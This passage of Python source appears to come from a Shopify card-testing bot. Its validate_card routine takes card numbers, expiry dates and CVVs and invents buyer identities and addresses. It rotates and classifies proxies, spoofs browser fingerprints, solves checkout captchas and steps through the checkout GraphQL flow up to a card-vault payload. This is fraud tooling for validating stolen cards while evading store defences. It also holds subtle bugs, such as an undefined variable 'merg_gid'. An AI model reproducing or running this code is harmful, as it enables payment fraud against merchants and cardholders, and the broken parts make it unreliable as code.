    Only PROXY_DEAD and PROXY_HANG should trigger bot-side rotation.
    """
    msg = str(ex).lower() if ex else ""
    tname = type(ex).__name__.lower() if ex else ""

    if status in (429, 430, 403):
        return "PROXY_BLOCKED"
    if status and 200 <= status < 300:
        return "SITE_ERROR"

    if "timeout" in msg or "timed out" in msg or "timeouterror" in tname:
        return "PROXY_HANG"
    if any(k in msg for k in ("407", "proxy authentication", "proxy auth",
                               "auth required", "authentication required")):
        return "PROXY_DEAD"
    if any(k in msg for k in ("connection refused", "connection reset",
                               "could not resolve proxy", "name or service not known",
                               "no route to host", "network is unreachable",
                               "failed to connect to proxy", "could not connect to proxy",
                               "connection to proxy", "tunnel connection failed",
                               "proxy connect aborted", "socks connection failed",
                               "econnrefused", "econnreset", "enotfound", "ehostunreach",
                               "econnaborted", "etimedout")):
        return "PROXY_DEAD"
    if any(k in msg for k in ("ssl", "tls", "certificate")):
        return "PROXY_DEAD"
    if any(k in msg for k in ("dns", "resolve")):
        return "PROXY_DEAD"
    return "SITE_ERROR"


async def _fetch_products(
    base_url: str,
    proxy_str: Optional[str] = None,
    max_price: float = MAX_PRICE,
) -> tuple[Optional[dict], list[dict], Optional[str]]:
    if not base_url.startswith("http"):
        base_url = "https://" + base_url

    hostname = urlparse(base_url).netloc
    now      = time.time()

    cached = _product_cache.get(hostname)
    if cached and (now - cached["ts"]) < CACHE_TTL:
        return cached.get("product"), cached.get("candidates", []), cached.get("err")

    session, owned = _make_session(proxy_str)

    try:
        all_variants: list[dict] = []
        urls_to_try = [
            f"{base_url}/products.json?limit=250&sort_by=price-ascending",
            f"{base_url}/products.json?limit=250",
        ]
        for url in urls_to_try:
            try:
                resp = await asyncio.wait_for(
                    session.get(url, allow_redirects=True, timeout=FAST_TIMEOUT),
                    timeout=PROXIED_CALL_TIMEOUT + 5,
                )
                if resp.status_code == 200:
                    data     = orjson.loads(resp.content)
                    products = data.get("products", [])
                    if products:
                        all_variants = products
                        break
                elif resp.status_code in (429, 430):
                    err = "THROTTLED"
                    _product_cache[hostname] = {"product": None, "candidates": [], "err": err, "ts": now}
                    return None, [], err
            except (asyncio.TimeoutError, RequestsError):
                continue
            except Exception:
                continue

        candidates: list[dict] = []
        any_variant: list[dict] = []
        best: Optional[dict] = None
        best_price = float("inf")
        cheapest_any: Optional[dict] = None
        cheapest_any_price = float("inf")

        if not all_variants:
            try:
                import xml.etree.ElementTree as ET
                import re as _re
                sitemap_url = f"{base_url}/sitemap_products_1.xml"
                smap_resp = await asyncio.wait_for(
                    session.get(sitemap_url, allow_redirects=True, timeout=FAST_TIMEOUT),
                    timeout=PROXIED_CALL_TIMEOUT + 5,
                )
                if smap_resp.status_code == 200:
                    root = ET.fromstring(smap_resp.content)
                    urls = []
                    for child in root:
                        if child.tag.endswith('url'):
                            for loc in child:
                                if loc.tag.endswith('loc'):
                                    urls.append(loc.text)

                    if urls:
                        sample_urls = random.sample(urls, min(25, len(urls)))
                        for purl in sample_urls:
                            try:
                                p_resp = await asyncio.wait_for(
                                    session.get(purl, allow_redirects=True, timeout=FAST_TIMEOUT),
                                    timeout=PROXIED_CALL_TIMEOUT + 5,
                                )
                                matches = _re.finditer(
                                    r'"id":(\d+).*?"inStock":true.*?,"price":([\d.]+)',
                                    p_resp.text,
                                )
                                for m in matches:
                                    variant_id = m.group(1)
                                    price = float(m.group(2))
                                    if price <= 0:
                                        continue
                                    entry = {
                                        "site":       base_url,
                                        "price":      f"{price:.2f}",
                                        "price_f":    price,
                                        "variant_id": str(variant_id),
                                        "title":      "Product",
                                        "handle":     "",
                                    }
                                    any_variant.append(entry)
                                    if price < cheapest_any_price:
                                        cheapest_any_price = price
                                        cheapest_any       = entry
                                    if price <= max_price:
                                        candidates.append(entry)
                                        if price < best_price:
                                            best_price = price
                                            best       = entry
                            except Exception:
                                pass
            except Exception:
                pass

            if not any_variant:
                err = "No products found"
                _product_cache[hostname] = {"product": None, "candidates": [], "err": err, "ts": now}
                return None, [], err
        else:
            for product in all_variants:
                for variant in product.get("variants", []):
                    try:
                        avail = variant.get("available", True)
                        if avail is False:
                            continue
                        price = float(variant.get("price") or "0")
                    except (ValueError, TypeError):
                        continue
                    if price <= 0:
                        continue

                    entry = {
                        "site":       base_url,
                        "price":      f"{price:.2f}",
                        "price_f":    price,
                        "variant_id": str(variant["id"]),
                        "title":      product.get("title", "Product"),
                        "handle":     product.get("handle", ""),
                    }
                    any_variant.append(entry)

                    if price < cheapest_any_price:
                        cheapest_any_price = price
                        cheapest_any       = entry

                    if price <= max_price:
                        candidates.append(entry)
                        if price < best_price:
                            best_price = price
                            best       = entry

        fallback_used = False
        if not candidates and cheapest_any is not None:
            candidates = [cheapest_any]
            best       = cheapest_any
            best_price = cheapest_any_price
            fallback_used = True
            log.warning(
                "[API] No variant under $%.2f on %s — falling back to cheapest ($%.2f)",
                max_price, hostname, cheapest_any_price,
            )

        if not best:
            err = f"No products available"
            _product_cache[hostname] = {"product": None, "candidates": [], "err": err, "ts": now}
            return None, [], err

        _product_cache[hostname] = {
            "product":    best,
            "candidates": candidates,
            "err":        None,
            "ts":         now,
            "fallback":   fallback_used,
        }
        return best, candidates, None

    except (asyncio.TimeoutError, RequestsError):
        err = "Timeout"
        return None, [], err
    except Exception as ex:
        return None, [], str(ex)
    finally:
        if owned:
            res = session.close()
            if asyncio.iscoroutine(res):
                await res


async def validate_card(
    cc:         str,
    month:      str,
    year:       str,
    cvv:        str,
    site_url:   str,
    variant_id: Optional[str] = None,
    proxy_str:  Optional[str] = None,
    max_price:  Optional[float] = None,
) -> dict:
    t0       = time.time()
    gateway  = "UNKNOWN"
    price    = "0.00"
    currency = "USD"
    product_title = ""
    effective_max_price = max_price if max_price is not None else MAX_PRICE

    site_url = site_url.strip()
    ourl     = site_url if site_url.startswith("http") else f"https://{site_url}"
    hostname = urlparse(ourl).netloc
    proxy    = _parse_proxy(proxy_str)
    ua       = random.choice(USER_AGENTS)

    _path_lower = urlparse(ourl).path.lower()
    _m_cart = re.search(r'/cart/(\d+):(\d+)', _path_lower)
    is_cart_permalink = _m_cart is not None
    permalink_variant_id = _m_cart.group(1) if _m_cart else None
    permalink_quantity   = int(_m_cart.group(2)) if _m_cart else 1

    def _r(response: str, charged: str = "False", approved: str = "False",
           message: Optional[str] = None,
           is_site_error: Optional[bool] = None,
           proxy_dead: bool = False) -> dict:
        code_upper = response.upper()
        if is_site_error is None:
            is_site_error = code_upper not in KNOWN_CARD_RESPONSES

        final_gateway = gateway if gateway and gateway != "UNKNOWN" else "Shopify Payments"
        proxy_status  = "Dead" if proxy_dead else "Live"

        return {
            "Response":     response,
            "Message":      message or response,
            "code":         response,
            "decline_code": response,
            "Gateway":      final_gateway,
            "Price":        price,
            "Proxy":        proxy_status,
            "Status":       (not is_site_error),
            "Gate":         final_gateway,
            "CC":           f"{cc}|{month}|{year}|{cvv}",
            "Product":      product_title,
            "Site":         ourl,
            "Charged":      charged,
            "Approved":     approved,
            "Time":         f"{round(time.time() - t0, 2)}s",
            "Retry":        is_site_error,
        }

    sem = _site_semaphores[hostname]

    proxy_parsed = _parse_proxy(proxy_str) if proxy_str else None
    proxies_dict = {"http": proxy_parsed, "https": proxy_parsed} if proxy_parsed else None
    try:
        _fast_sess = AsyncSession(
            impersonate="chrome",
            timeout=FAST_TIMEOUT,
            proxies=proxies_dict,
            verify=False,
        )
        session = LoggedSession(_fast_sess)
        owned = True
    except Exception:
        session, owned = _make_session(proxy_str)

    try:
        _direct_sess = AsyncSession(
            impersonate="chrome",
            timeout=FAST_TIMEOUT,
            verify=False,
        )
        direct_session = LoggedSession(_direct_sess)
        direct_owned = True
    except Exception:
        direct_session = session
        direct_owned = False

    async with sem:
        try:
            addr         = _pick_address(ourl)
            country_code = addr["countryCode"]
            first, last, email = _random_identity()
            phone  = addr["phone"]
            street = addr["address1"]
            city   = addr["city"]
            state  = addr["zoneCode"]
            s_zip  = addr["postalCode"]

            if is_cart_permalink:
                variant_id    = permalink_variant_id
                price         = "0.01"
                product_title = "Cart Permalink"
                all_candidates = []
                cart_added = True
                final_variant_id = variant_id
            else:
                best, all_candidates, err = await _fetch_products(ourl, proxy_str)

                if all_candidates:
                    candidates_under_max = [c for c in all_candidates if float(c.get("price", 999999)) <= effective_max_price]
                else:
                    candidates_under_max = [best] if (best and float(best.get("price", 999999)) <= effective_max_price) else []

                if not variant_id:
                    if not candidates_under_max:
                        cheapest_price = best.get("price", "N/A") if best else "N/A"
                        return _r(f"PRICE_OVER_MAX: cheapest ${cheapest_price} > ${effective_max_price:.2f}",
                                  message=f"Cheapest ${cheapest_price} > ${effective_max_price:.2f}",
                                  is_site_error=True)
                    chosen_prod   = random.choice(candidates_under_max)
                    variant_id    = chosen_prod["variant_id"]
                    price         = chosen_prod["price"]
                    product_title = chosen_prod.get("title", "")
                else:
                    matched = next(
                        (c for c in (all_candidates or []) if str(c.get("variant_id")) == str(variant_id)),
                        None,
                    )
                    if not matched:
                        return _r(f"PRICE_OVER_MAX: variant {variant_id} not in product list",
                                  message="Variant not found",
                                  is_site_error=True)
                    price         = matched["price"]
                    product_title = matched.get("title", "")

                try:
                    if float(price) > effective_max_price:
                        return _r(f"PRICE_OVER_MAX: base price ${price} > ${effective_max_price:.2f}",
                                  message=f"${price} > ${effective_max_price:.2f}",
                                  is_site_error=True)
                except (ValueError, TypeError):
                    pass
                cart_added = False
                final_variant_id = None

            base_headers = {
                "User-Agent":         ua,
                "Accept":             "application/json, text/plain, */*",
                "Accept-Language":    "en-US,en;q=0.9",
                "Content-Type":       "application/json",
                "Origin":             f"https://{hostname}",
                "Referer":            f"https://{hostname}/",
                "sec-ch-ua":          '"Chromium";v="136", "Not_A.Brand";v="24"',
                "sec-ch-ua-mobile":   "?0",
                "sec-ch-ua-platform": '"Windows"',
            }

            # ────────────────────────────────────────────────────────
            # v3.9 PERMALINK: retry on FRESH proxy, classify failure
            # ────────────────────────────────────────────────────────
            if is_cart_permalink:
                checkout_url = None
                page_text    = None
                cr           = None
                tried_proxies: list[Optional[str]] = []
                last_failure = None
                last_failure_kind = None

                for rot in range(PERMALINK_MAX_PROXY_ROTATIONS + 1):
                    if rot > 0 and not proxy_str:
                        break
                    if rot == 0:
                        use_proxy = proxy_str
                    else:
                        use_proxy = proxy_str

                    proxies_dict_r = {"http": _parse_proxy(use_proxy), "https": _parse_proxy(use_proxy)} if use_proxy else None
                    if rot > 0:
                        try:
                            if owned:
                                res = session.close()
                                if asyncio.iscoroutine(res):
                                    await res
                        except Exception:
                            pass
                        try:
                            _rot_sess = AsyncSession(
                                impersonate="chrome",
                                timeout=FAST_TIMEOUT,
                                proxies=proxies_dict_r,
                                verify=False,
                            )
                            session = LoggedSession(_rot_sess)
                            owned = True
                        except Exception:
                            session, owned = _make_session(use_proxy)

                    try:
                        cr = await asyncio.wait_for(
                            session.get(
                                ourl,
                                allow_redirects=True,
                                headers={**base_headers,
                                         "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"},
                                timeout=FAST_TIMEOUT,
                            ),
                            timeout=PROXIED_CALL_TIMEOUT,
                        )
                        # 429/430/403 = Shopify blocked this proxy. Retry next.
                        if cr.status_code in (429, 430, 403):
                            last_failure = f"HTTP {cr.status_code}"
                            last_failure_kind = "PROXY_BLOCKED"
                            tried_proxies.append(use_proxy)
                            continue
                        if cr.status_code >= 500:
                            last_failure = f"HTTP {cr.status_code}"
                            last_failure_kind = "PROXY_BLOCKED"
                            tried_proxies.append(use_proxy)
                            continue
                        checkout_url = str(cr.url)
                        page_text    = cr.text
                        break
                    except asyncio.TimeoutError:
                        last_failure = f"Permalink GET hung through proxy > {PROXIED_CALL_TIMEOUT:.0f}s"
                        last_failure_kind = "PROXY_HANG"
                        tried_proxies.append(use_proxy)
                        continue
                    except RequestsError as ex:
                        kind = _classify_proxy_failure(ex)
                        last_failure = f"Permalink GET failed ({kind}): {str(ex)[:100]}"
                        last_failure_kind = kind
                        tried_proxies.append(use_proxy)
                        continue
                    except Exception as ex:
                        kind = _classify_proxy_failure(ex)
                        last_failure = f"{kind}: {type(ex).__name__}: {str(ex)[:80]}"
                        last_failure_kind = kind
                        tried_proxies.append(use_proxy)
                        continue

                if checkout_url is None:
                    # Exhausted rotations. Now decide what to report.
                    if last_failure_kind in ("PROXY_DEAD", "PROXY_HANG"):
                        return _r("PROXY_ERROR",
                                  message=last_failure or "Proxy failed on all rotations",
                                  proxy_dead=True, is_site_error=True)
                    if last_failure_kind == "PROXY_BLOCKED":
                        return _r("SITE_ERROR",
                                  message=f"Proxy reached Shopify but was blocked: {last_failure}",
                                  is_site_error=True)
                    return _r("SITE_ERROR",
                              message=last_failure or "Permalink GET failed",
                              is_site_error=True)
            else:
                cart_added = False
                for payload, ct in [
                    (f"id={variant_id}&quantity=1",
                     "application/x-www-form-urlencoded"),
                    (orjson.dumps({"items": [{"id": int(variant_id), "quantity": 1}]}),
                     "application/json"),
                ]:
                    try:
                        r = await asyncio.wait_for(
                            session.post(
                                f"https://{hostname}/cart/add.js",
                                data=payload,
                                headers={**base_headers, "Content-Type": ct, "Accept": "application/json"},
                                timeout=FAST_TIMEOUT,
                            ),
                            timeout=PROXIED_CALL_TIMEOUT,
                        )
                        if r.status_code == 200:
                            cart_added = True
                            break
                    except asyncio.TimeoutError:
                        return _r("PROXY_ERROR",
                                  message=f"Cart add hung through proxy > {PROXIED_CALL_TIMEOUT:.0f}s",
                                  proxy_dead=True, is_site_error=True)
                    except Exception:
                        continue

                if not cart_added:
                    return _r("CART_FAILED", message="Could not add to cart", is_site_error=True)

                try:
                    cr = await asyncio.wait_for(
                        session.post(
                            f"https://{hostname}/checkout/",
                            allow_redirects=True,
                            headers={**base_headers,
                                     "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"},
                            timeout=FAST_TIMEOUT,
                        ),
                        timeout=PROXIED_CALL_TIMEOUT,
                    )
                    checkout_url = str(cr.url)
                    page_text    = cr.text
                except asyncio.TimeoutError:
                    return _r("PROXY_ERROR",
                              message=f"Checkout POST hung through proxy > {PROXIED_CALL_TIMEOUT:.0f}s",
                              proxy_dead=True, is_site_error=True)
                except RequestsError as ex:
                    kind = _classify_proxy_failure(ex)
                    proxy_dead = kind in ("PROXY_DEAD", "PROXY_HANG")
                    return _r("PROXY_ERROR" if proxy_dead else "SITE_ERROR",
                              message=f"Checkout POST failed ({kind}): {str(ex)[:100]}",
                              proxy_dead=proxy_dead, is_site_error=True)
                except Exception as ex:
                    return _r(f"CHECKOUT_FAILED: {type(ex).__name__}",
                              message=str(ex)[:100],
                              is_site_error=True)

            captcha_indicators = ('hcaptcha', 'recaptcha', 'turnstile',
                                  'cf-challenge', 'challenge-platform')
            if any(ind in page_text.lower() for ind in captcha_indicators):
                log.warning("[CAPTCHA] Detected on checkout page — solving...")
                captcha_token = await detect_and_solve_captcha(checkout_url, page_text, debug=True)
                if captcha_token:
                    log.warning("[CAPTCHA] Solved! Retrying with token...")
                    try:
                        cr2 = await asyncio.wait_for(
                            session.get(
                                checkout_url,
                                allow_redirects=True,
                                headers={**base_headers,
                                         "Accept": "text/html,application/xhtml+xml,*/*;q=0.8",
                                         "x-captcha-token": captcha_token,
                                         "x-turnstile-token": captcha_token,
                                         "x-hcaptcha-token": captcha_token},
                                timeout=FAST_TIMEOUT,
                            ),
                            timeout=PROXIED_CALL_TIMEOUT,
                        )
                        if cr2.status_code == 200 and len(cr2.text) > len(page_text) * 0.5:
                            page_text = cr2.text
                            checkout_url = str(cr2.url)
                    except Exception as ex:
                        log.warning("captcha retry failed: %s", ex)
                else:
                    log.warning("[CAPTCHA] Solve failed — continuing anyway")

            _sst_check = _extract_sst(page_text, dict(cr.headers) if 'cr' in dir() and cr is not None else {})
            if _looks_like_login_wall(checkout_url) and not _sst_check:
                return _r("SITE_REQUIRES_LOGIN", message="Store requires login", is_site_error=True)

            m = re.search(r"/checkouts/cn/([^/?#]+)", checkout_url)
            if m:
                attempt_token = m.group(1)
            else:
                attempt_token = checkout_url.rstrip("/").split("/")[-1].split("?")[0]

            if not attempt_token or len(attempt_token) < 4:
                return _r("NO_ATTEMPT_TOKEN", message="No attempt token in URL", is_site_error=True)

            sst = _sst_check or _extract_sst(page_text, {})
            if not sst:
                return _r("NO_SESSION_TOKEN", message="No session token in HTML", is_site_error=True)

            queue_token = (
                _extract(page_text, 'queueToken&quot;:&quot;', "&quot;") or
                _extract(page_text, '"queueToken":"', '"')
            )
            stable_id = (
                _extract(page_text, 'stableId&quot;:&quot;', "&quot;") or
                _extract(page_text, '"stableId":"', '"') or
                "1"
            )

            merch_gid = (
                _extract(page_text, "ProductVariantMerchandise/", "&quot;") or
                _extract(page_text, "ProductVariantMerchandise/", '&q') or
                _extract(page_text, '"merchandiseId":"gid://shopify/ProductVariantMerchandise/', '"') or
                str(final_variant_id)
            )

            for s, e in [
                ('currencyCode&quot;:&quot;', "&quot;"),
                ('"currencyCode":"', '"'),
            ]:
                val = _extract(page_text, s, e)
                if val and len(val) == 3 and val.isalpha():
                    currency = val.upper()
                    break

            addr         = _pick_address(ourl, currency)
            country_code = addr["countryCode"]
            phone        = addr["phone"]
            street       = addr["address1"]
            city         = addr["city"]
            state        = addr["zoneCode"]
            s_zip        = addr["postalCode"]

            subtotal = (
                _extract(page_text,
                         'subtotalBeforeTaxesAndShipping&quot;:{&quot;value&quot;:{&quot;amount&quot;:&quot;',
                         "&quot;") or
                _extract(page_text,
                         '"subtotalBeforeTaxesAndShipping":{"value":{"amount":"', '"')
            )
            if not subtotal:
                m2 = re.search(r'"price":\s*"([\d.]+)"', page_text)
                subtotal = m2.group(1) if m2 else "0.01"

            unescaped  = page_text.replace("&quot;", '"').replace("&amp;", "&")
            build_id   = None
            m3         = re.search(r'"commitSha"\s*:\s*"([a-f0-9]{40})"', unescaped)
            if m3:
                build_id = m3.group(1)

            source_token = _extract(page_text, 'name="serialized-sourceToken" content="', '"')
            if source_token:
                source_token = source_token.replace("&quot;", "").strip('"')

            ident_sig = None
            m4 = re.search(r'checkoutCardsinkCallerIdentificationSignature":"([^"]+)"', unescaped)
            if m4:
                ident_sig = m4.group(1)

            graphql_url = f"https://{hostname}/checkouts/unstable/graphql"

            gql_headers = {
                **base_headers,
                "shopify-checkout-client":  "checkout-web/1.0",
                "shopify-checkout-source":  f'id="{attempt_token}", type="cn"',
                "x-checkout-one-session-token": sst,
                "sec-fetch-dest": "empty",
                "sec-fetch-mode": "cors",
                "sec-fetch-site": "same-origin",
            }
            if build_id:
                gql_headers["x-checkout-web-build-id"]     = build_id
                gql_headers["x-checkout-web-deploy-stage"] = "production"
            if source_token:
                gql_headers["x-checkout-web-source-id"] = source_token

            merch_id_full   = f"gid://shopify/ProductVariantMerchandise/{merg_gid}"
            variant_id_full = f"gid://shopify/ProductVariant/{final_variant_id}"

            def _base_vars() -> dict:
                return {
                    "sessionInput":  {"sessionToken": sst},
                    "queueToken":    queue_token or "",
                    "discounts":     {"lines": [], "acceptUnexpectedDiscounts": True},
                    "delivery": {
                        "deliveryLines": [{
                            "destination": {
                                "partialStreetAddress": {
                                    "address1": street, "address2": "", "city": city,
                                    "countryCode": country_code, "postalCode": s_zip,
                                    "firstName": first, "lastName": last,
                                    "zoneCode": state, "phone": phone,
                                }
                            },
                            "selectedDeliveryStrategy": {
                                "deliveryStrategyMatchingConditions": {
                                    "estimatedTimeInTransit": {"any": True},
                                    "shipments":              {"any": True},
                                },
                                "options": {},
                            },
                            "targetMerchandiseLines": {"any": True},
                            "deliveryMethodTypes":    ["SHIPPING"],
                            "expectedTotalPrice":     {"any": True},
                            "destinationChanged":     True,
                        }],
                        "noDeliveryRequired":          [],
                        "useProgressiveRates":         False,
                        "prefetchShippingRatesStrategy": None,
                        "supportsSplitShipping":       True,
                    },
                    "merchandise": {
                        "merchandiseLines": [{
                            "stableId": stable_id,
                            "merchandise": {
                                "productVariantReference": {
                                    "id":               merch_id_full,
                                    "variantId":        variant_id_full,
                                    "properties":       [],
                                    "sellingPlanId":    None,
                                    "sellingPlanDigest": None,
                                }
                            },
                            "quantity":             {"items": {"value": 1}},
                            "expectedTotalPrice":   {"value": {"amount": subtotal, "currencyCode": currency}},
                            "lineComponentsSource": None,
                            "lineComponents":       [],
                        }]
                    },
                    "payment": {
                        "totalAmount": {"any": True},
                        "paymentLines": [],
                        "billingAddress": {
                            "streetAddress": {
                                "address1": "", "city": "", "countryCode": country_code,
                                "lastName": "", "zoneCode": state, "phone": "",
                            }
                        },
                    },
                    "buyerIdentity": {
                        "customer":          {"presentmentCurrency": currency, "countryCode": country_code},
                        "email":             email,
                        "emailChanged":      False,
                        "phoneCountryCode":  country_code,
                        "marketingConsent":  [{"email": {"value": email}}],
                        "shopPayOptInPhone": {"countryCode": country_code},
                        "rememberMe":        False,
                    },
                    "tip":   {"tipLines": []},
                    "taxes": {
                        "proposedAllocations":         None,
                        "proposedTotalAmount":         {"value": {"amount": "0", "currencyCode": currency}},
                        "proposedTotalIncludedAmount": None,
                        "proposedMixedStateTotalAmount": None,
                        "proposedExemptions":          [],
                    },
                    "note":               {"message": None, "customAttributes": []},
                    "localizationExtension": {"fields": []},
                    "nonNegotiableTerms": None,
                    "scriptFingerprint":  {
                        "signature":             None, "signatureUuid":         None,
                        "lineItemScriptChanges": [], "paymentScriptChanges": [],
                        "shippingScriptChanges": [],
                    },
                    "optionalDuties": {"buyerRefusesDuties": False},
                    "deliveryExpectations": {"deliveryExpectationLines": []},
                    "memberships": {"memberships": []},
                    "cartMetafields": [],
                }

            ship_vars      = _base_vars()
            resp_json: Any = None

            for attempt in range(2):
                try:
                    r = await asyncio.wait_for(
                        direct_session.post(
                            graphql_url,
                            params={"operationName": "Proposal"},
                            headers=gql_headers,
                            json={"query": QUERY_PROPOSAL_SHIPPING, "variables": ship_vars,
                                  "operationName": "Proposal"},
                            timeout=FAST_TIMEOUT,
                        ),
                        timeout=FAST_TIMEOUT,
                    )
                    resp_json = orjson.loads(r.content)
                except (orjson.JSONDecodeError, asyncio.TimeoutError, RequestsError):
                    if attempt < 1:
                        await asyncio.sleep(0.5)
                    continue

                data = resp_json.get("data", {}) or {}
                if data.get("session"):
                    break

                gql_errs = resp_json.get("errors", []) or []
                if gql_errs:
                    interpreted = _parse_gql_errors(gql_errs)
                    if interpreted in ("SESSION_EXPIRED", "SITE_REQUIRES_LOGIN",
                                       "THROTTLED", "NO_PRODUCT"):
                        return _r(interpreted, message=str(gql_errs[:1])[:120], is_site_error=True)
                    if attempt < 1:
                        await asyncio.sleep(0.5)
                        continue
                    return _r(interpreted if interpreted != "GRAPHQL_ERROR"
                              else "GRAPHQL_ERROR",
                              message=str(gql_errs[:1])[:120],
                              is_site_error=True)

            if not resp_json or not (resp_json.get("data") or {}).get("session"):
                return _r("GRAPHQL_ERROR", message="No session in shipping response", is_site_error=True)

            try:
                _ship_sst = r.headers.get("x-checkout-one-session-token")
                if _ship_sst:
                    sst = _ship_sst
                    gql_headers["x-checkout-one-session-token"] = sst
            except Exception:
                pass

            session_data = resp_json["data"]["session"]
            negotiate    = session_data.get("negotiate") or {}

            neg_errors = negotiate.get("errors") or []
            if neg_errors:
                code = _parse_gql_errors(neg_errors)
                if code != "GRAPHQL_ERROR":
                    return _r(code, message=str(neg_errors[:1])[:120], is_site_error=True)

            result_obj  = negotiate.get("result") or {}
            result_type = result_obj.get("__typename", "")

            if result_type == "CheckpointDenied":
                return _r("CHECKPOINTDENIED", message="Checkpoint denied", is_site_error=True)
            if result_type in ("Throttled", "TooManyRequests"):
                return _r("THROTTLED", message="Rate limited", is_site_error=True)
            if result_type == "NegotiationResultFailed":
                return _r("NEGOTIATE_FAILED", message="Negotiation failed", is_site_error=True)

            checkpoint_data = result_obj.get("checkpointData")
            seller          = result_obj.get("sellerProposal") or {}

            if not seller:
                return _r("NO_SELLER_PROPOSAL", message="No seller proposal", is_site_error=True)

            running_total_data = seller.get("runningTotal") or {}
            running_total      = running_total_data.get("value", {}).get("amount") or running_total_data.get("amount", "0")

            delivery_data     = seller.get("delivery") or {}
            delivery_strategy = ""
            shipping_amount   = 0.0
            if delivery_data.get("__typename") == "FilledDeliveryTerms":
                d_lines = delivery_data.get("deliveryLines") or []
                if d_lines:
                    strategies = d_lines[0].get("availableDeliveryStrategies") or []
                    if strategies:
                        delivery_strategy = strategies[0].get("handle", "")
                        try:
                            amt_data = strategies[0].get("amount") or {}
                            shipping_amount = float(
                                amt_data.get("value", {}).get("amount") or amt_data.get("amount") or "0"
                            )
                        except (ValueError, TypeError):
                            shipping_amount = 0.0

            tax_data   = seller.get("tax") or {}
            tax_amount = 0.0
            if tax_data.get("__typename") == "FilledTaxTerms":
                try:
                    tax_amt_data = tax_data.get("totalTaxAmount") or {}
                    tax_amount = float(
                        tax_amt_data.get("value", {}).get("amount") or tax_amt_data.get("amount") or "0"
                    )
                except (ValueError, TypeError):
                    pass

            payment_data       = seller.get("payment") or {}
            payment_identifier = None
            if payment_data.get("__typename") == "FilledPaymentTerms":
                avail_lines = payment_data.get("availablePaymentLines") or []
                for line in avail_lines:
                    pm = line.get("paymentMethod") or {}
                    if _is_shopify_payments_gateway(pm):
                        payment_identifier = pm.get("paymentMethodIdentifier")
                        gateway = (pm.get("extensibilityDisplayName") or
                                   pm.get("name") or "Shopify Payments")
                        price = f"{float(running_total) + shipping_amount + tax_amount:.2f}"
                        try:
                            if float(price) > effective_max_price:
                                return _r(
                                    f"PRICE_OVER_MAX: total ${price} > ${effective_max_price:.2f}",
                                    message=f"Total ${price} > ${effective_max_price:.2f}",
                                    is_site_error=True
                                )
                        except (ValueError, TypeError):
                            pass
                        break

            if not payment_identifier:
                return _r("NO_SHOPIFY_PAYMENTS_GATEWAY",
                          message="Store does not use Shopify Payments",
                          is_site_error=True)

            deliv_vars = copy.deepcopy(ship_vars)
            deliv_vars["sessionInput"]["sessionToken"] = sst

            deliv_vars["delivery"]["deliveryLines"][0].update({
                "destination": {
                    "streetAddress": {
                        "address1": street, "address2": "", "city": city,
                        "countryCode": country_code, "postalCode": s_zip,
                        "firstName": first, "lastName": last,
                        "zoneCode": state, "phone": phone,
                    }
                },
                "selectedDeliveryStrategy": {
                    "deliveryStrategyByHandle": {
                        "handle": delivery_strategy, "customDeliveryRate": False
                    },
                    "options": {},
                },
                "targetMerchandiseLines": {"lines": [{"stableId": stable_id}]},
                "expectedTotalPrice": {
                    "value": {"amount": str(shipping_amount), "currencyCode": currency}
                },
                "destinationChanged": False,
            })
            deliv_vars["payment"]["billingAddress"] = {
                "streetAddress": {
                    "address1": street, "address2": "", "city": city,
                    "countryCode": country_code, "postalCode": s_zip,
                    "firstName": first, "lastName": last,
                    "zoneCode": state, "phone": phone,
                }
            }
            deliv_vars["taxes"]["proposedTotalAmount"] = {
                "value": {"amount": str(tax_amount), "currencyCode": currency}
            }
            deliv_vars["buyerIdentity"]["shopPayOptInPhone"] = {
                "number": phone, "countryCode": country_code
            }
            if checkpoint_data:
                deliv_vars["checkpointData"] = checkpoint_data

            try:
                dr = await asyncio.wait_for(
                    direct_session.post(
                        graphql_url,
                        params={"operationName": "Proposal"},
                        headers=gql_headers,
                        json={"query": QUERY_PROPOSAL_DELIVERY, "variables": deliv_vars,
                              "operationName": "Proposal"},
                        timeout=FAST_TIMEOUT,
                    ),
                    timeout=FAST_TIMEOUT,
                )
                d_resp = orjson.loads(dr.content)
                _del_sst = dr.headers.get("x-checkout-one-session-token")
                if _del_sst:
                    sst = _del_sst
                    gql_headers["x-checkout-one-session-token"] = sst

                d_result = (
                    d_resp.get("data", {}).get("session", {})
                    .get("negotiate", {}).get("result", {})
                )
                if d_result:
                    d_typename = d_result.get("__typename", "")
                    if d_typename == "SubmittedForCompletion":
                        return _r("NO_PAYMENT_REQUIRED",
                                  message="Order auto-submitted before card entry",
                                  is_site_error=True)
                    _new_checkpoint = d_result.get("checkpointData")
                    if _new_checkpoint:
                        checkpoint_data = _new_checkpoint
                    d_seller = d_result.get("sellerProposal") or {}
                    d_total  = d_seller.get("total") or d_seller.get("runningTotal") or {}
                    d_amt    = d_total.get("value", {}).get("amount") or d_total.get("amount")
                    if d_amt:
                        running_total = d_amt
                        try:
                            price = f"{float(running_total):.2f}"
                        except (ValueError, TypeError):
                            pass
                    d_delivery = d_seller.get("delivery") or {}
                    if d_delivery.get("__typename") == "FilledDeliveryTerms":
                        d_d_lines = d_delivery.get("deliveryLines") or []
                        if d_d_lines:
                            d_strategies = d_d_lines[0].get("availableDeliveryStrategies") or []
                            d_selected = d_d_lines[0].get("selectedDeliveryStrategy") or {}
                            if d_selected.get("handle"):
                                delivery_strategy = d_selected["handle"]
                            elif d_strategies:
                                delivery_strategy = d_strategies[0].get("handle", delivery_strategy)
                    d_tax = d_seller.get("tax") or {}
                    if d_tax.get("__typename") == "FilledTaxTerms":
                        d_tax_amt = d_tax.get("totalTaxAmount") or {}
                        try:
                            tax_amount = float(
                                d_tax_amt.get("value", {}).get("amount") or
                                d_tax_amt.get("amount") or "0"
                            )
                        except (ValueError, TypeError):
                            pass
            except Exception as ex:
                log.debug("delivery proposal error: %s", ex)

            vault_payload = {
                "credit_card": {
                    "number":             cc,
                    "month":              int(month),
                    "year":               int(f"20{year}"),
                    "verification_value": cvv,
                    "name":               f"{first} {last}",
                    "start_month":        None,
                    "start_year":         None,
                    "issue_number":       "",
                },
                "payment_session_scope": hostname,
            }
            vault_headers = {
                "Content-Type":       "application/json",
                "Accept":             "application/json",
                "Accept-Language":    "en-US,en;q=0.9",
                "Origin":             "https://checkout.pci.shopifyinc.com",
                "User-Agent":         ua,
                "sec-ch-ua-mobile":   "?0",
                "sec-ch-ua-platform": '"Windows"',
            }
            if ident_sig:
